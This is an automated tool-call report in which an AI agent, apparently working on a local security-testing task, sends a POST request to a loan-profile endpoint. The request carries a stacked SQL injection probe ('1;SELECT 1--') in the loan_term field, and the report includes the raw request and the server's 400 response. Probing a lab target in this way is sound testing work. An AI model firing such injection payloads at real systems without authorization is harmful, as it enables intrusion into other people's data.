# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-24
- **Identifier**: post_profile_numeric_sql_stack
- **Call ID**: 3JDeBgojqQYNgguBiCOfwd5Xeut

## Parameters

Parameter generation took **7.27s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "post_profile_numeric_sql_stacking",
  "params": {
    "url": "http://127.0.0.1:32848/profile",
    "method": "POST",
    "post-params": "name=test&lastname=Doe&email=john@example.com&loan_amount=10000&loan_term=1;SELECT 1--&loan_payment=212.47",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "no",
    "keyword": "error",
    "redirect-times": 0,
    "timeout": 10
  },
  "call_expectations": "~5s; 302 means accepted as integer (1 truncated) parameterized query safe; 500/400 with SQL error confirms raw concatenation; 400 generic means app-level validation"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
keyword: error
method: POST
post-params: name=test&lastname=Doe&email=john@example.com&loan_amount=10000&loan_term=1;SELECT 1--&loan_payment=212.47
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32848/profile)
[info] request packet (429 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Content-Type: application/x-www-form-urlencoded
Content-Length: 110

name=test&lastname=Doe&email=john%40example.com&loan_amount=10000&loan_term=1%3BSELECT+1--&loan_payment=212.47
[info] remote 127.0.0.1:32848 is open
[info] dns: 206ns, connect: 209.799µs, server: 2.991855ms, total: 3.7646ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] response packet [size:422] saved to /home/djx/yakit-projects/temp/http-response-2933789325.txt
[info] response packet (422 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 07:59:04 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

[info] searching keyword pattern: error
``````````

## STDERR

(empty)
